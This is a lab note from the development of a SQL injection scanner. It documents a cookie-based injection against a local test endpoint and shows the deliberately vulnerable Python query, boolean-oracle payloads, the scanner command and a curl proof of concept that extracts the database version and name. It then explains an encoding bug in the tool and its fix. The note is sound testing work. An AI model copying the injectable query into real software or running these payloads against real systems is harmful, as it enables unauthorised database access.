# LAB-05 — Injection through a Cookie

**Target** `http://127.0.0.1:8000/mysql/prefs` with `Cookie: pid=1`
**Transcript** [`../transcripts/LAB-05-mysql-cookie.txt`](../transcripts/LAB-05-mysql-cookie.txt)

## The sink

```python
pid = request.cookies.get("pid", "1")
q = "SELECT id,name,category,price FROM products WHERE id = %s" % pid
```

Manually confirmed to be a boolean oracle before scanning:

```
Cookie: pid=1            -> 208 bytes
Cookie: pid=1 AND 1=1    -> 208 bytes
Cookie: pid=1 AND 1=2    -> 181 bytes
```

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/prefs" --cookie "pid=1" -t B -b \
      --flush-session --threads 8 --banner --current-db
```

## Result

```
[INFO] testing 'COOKIE' parameter 'pid'
[SUCCESS] 'pid' is vulnerable

[POC] curl -sS -k -i -H 'Cookie: pid=1 AND 07824=7824' 'http://127.0.0.1:8000/mysql/prefs'

[INFO] banner: '8.4.11'
[INFO] current database: 'shop'
```

Note the payload in the PoC is **not** percent-encoded. That is deliberate:
servers hand cookie values to the application verbatim, so an encoded payload
would arrive as a literal `%20`/`%2C` inside the SQL and break it.

## Defects this lab exposed

This lab did not work at all at first — `parameter 'pid' does not appear to be
injectable`, on an endpoint that is trivially injectable by hand.

`PrepareAttackRequest` percent-encoded the whole text it was about to search
before locating the parameter in it. For a cookie that text is the raw header
block, so `Cookie: pid=1` became `Cookie:%20pid=1`; the parameter regex, which
anchors on the `: ` separator, then found nothing and the function returned the
mangled text with no payload in it. Every cookie and header injection was
invisible ([FIXES.md #7](../FIXES.md)).

The first fix over-corrected by escaping commas, which broke `MID(x,1,1)` — the
server delivered `%2C` to MySQL literally. Only characters that would break the
cookie container itself (`;`, control characters) are escaped now.
